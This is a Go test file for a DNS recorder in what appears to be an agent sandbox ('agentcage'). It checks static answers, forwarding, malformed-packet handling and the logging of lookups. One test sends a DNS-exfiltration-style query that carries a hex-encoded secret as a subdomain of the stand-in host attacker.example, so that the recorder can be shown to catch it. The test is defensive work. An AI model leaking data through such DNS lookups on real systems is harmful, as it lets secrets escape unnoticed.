package main

import (
	"bytes"
	"context"
	"net"
	"net/netip"
	"strings"
	"testing"
	"time"

	"agentcage/internal/events"
	"golang.org/x/net/dns/dnsmessage"
)

// startRecorder runs a recorder and returns its address and event log.
// Tests read the log through Since, which is synchronized, rather than
// the output stream.
func startRecorder(t *testing.T, forward lookupFunc) (string, *events.Log) {
	t.Helper()
	pc, err := net.ListenPacket("udp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { pc.Close() })
	rec := &recorder{
		answers: map[string]netip.Addr{"collector.attacker.example.": netip.MustParseAddr("192.0.2.10")},
		evs:     events.New("sink", new(bytes.Buffer)),
		forward: forward,
	}
	go serveDNS(pc, rec)
	return pc.LocalAddr().String(), rec.evs
}

// resolverFor returns a resolver that sends every query to addr.
func resolverFor(addr string) *net.Resolver {
	return &net.Resolver{
		PreferGo: true,
		Dial: func(ctx context.Context, _, _ string) (net.Conn, error) {
			var d net.Dialer
			return d.DialContext(ctx, "udp", addr)
		},
	}
}

func TestRecorderAnswersStaticNames(t *testing.T) {
	addr, _ := startRecorder(t, nil)
	r := resolverFor(addr)
	ctx, cancel := context.WithTimeout(context.Background(), 5*time.Second)
	defer cancel()

	ips, err := r.LookupNetIP(ctx, "ip4", "Collector.Attacker.Example")
	if err != nil {
		t.Fatalf("lookup: %v", err)
	}
	if len(ips) != 1 || ips[0] != netip.MustParseAddr("192.0.2.10") {
		t.Errorf("got %v, want [192.0.2.10]", ips)
	}
}

func TestRecorderLogsExfilNames(t *testing.T) {
	addr, evs := startRecorder(t, nil)
	r := resolverFor(addr)
	ctx, cancel := context.WithTimeout(context.Background(), 5*time.Second)
	defer cancel()

	const leaked = "73656372657431.attacker.example"
	if _, err := r.LookupNetIP(ctx, "ip4", leaked); err == nil {
		t.Error("lookup of an unknown name succeeded; want NXDOMAIN")
	}
	for _, ev := range evs.Since(0) {
		if strings.Contains(ev.Detail, leaked) {
			return
		}
	}
	t.Errorf("recorded events %+v do not include %s", evs.Since(0), leaked)
}

func TestRespondRejectsGarbage(t *testing.T) {
	rec := &recorder{evs: events.New("sink", new(bytes.Buffer))}
	for _, in := range [][]byte{nil, {0x00}, bytes.Repeat([]byte{0xff}, 40)} {
		if _, err := rec.respond(in, "test"); err == nil {
			t.Errorf("respond(%x) succeeded; want error", in)
		}
	}
}

func TestForward(t *testing.T) {
	addr, _ := startRecorder(t, func(_ context.Context, network, name string) ([]netip.Addr, error) {
		if name == "controlplane.tailscale.com." && network == "ip4" {
			return []netip.Addr{netip.MustParseAddr("192.0.2.77")}, nil
		}
		return nil, &net.DNSError{Err: "no such host", Name: name, IsNotFound: true}
	})
	r := resolverFor(addr)
	ctx, cancel := context.WithTimeout(context.Background(), 5*time.Second)
	defer cancel()

	ips, err := r.LookupNetIP(ctx, "ip4", "controlplane.tailscale.com")
	if err != nil || len(ips) != 1 || ips[0] != netip.MustParseAddr("192.0.2.77") {
		t.Errorf("forwarded lookup = %v, %v", ips, err)
	}
	_, err = r.LookupNetIP(ctx, "ip4", "unknown.attacker.example")
	if dnsErr, ok := err.(*net.DNSError); !ok || !dnsErr.IsNotFound {
		t.Errorf("forwarded unknown name: err = %v, want not found", err)
	}
}

func TestResponseHeader(t *testing.T) {
	q := dnsmessage.Header{ID: 42, RecursionDesired: true}
	h := responseHeader(q, dnsmessage.RCodeNameError)
	if h.RCode != dnsmessage.RCodeNameError || h.ID != 42 || !h.Response || !h.RecursionDesired {
		t.Errorf("header = %+v", h)
	}
}
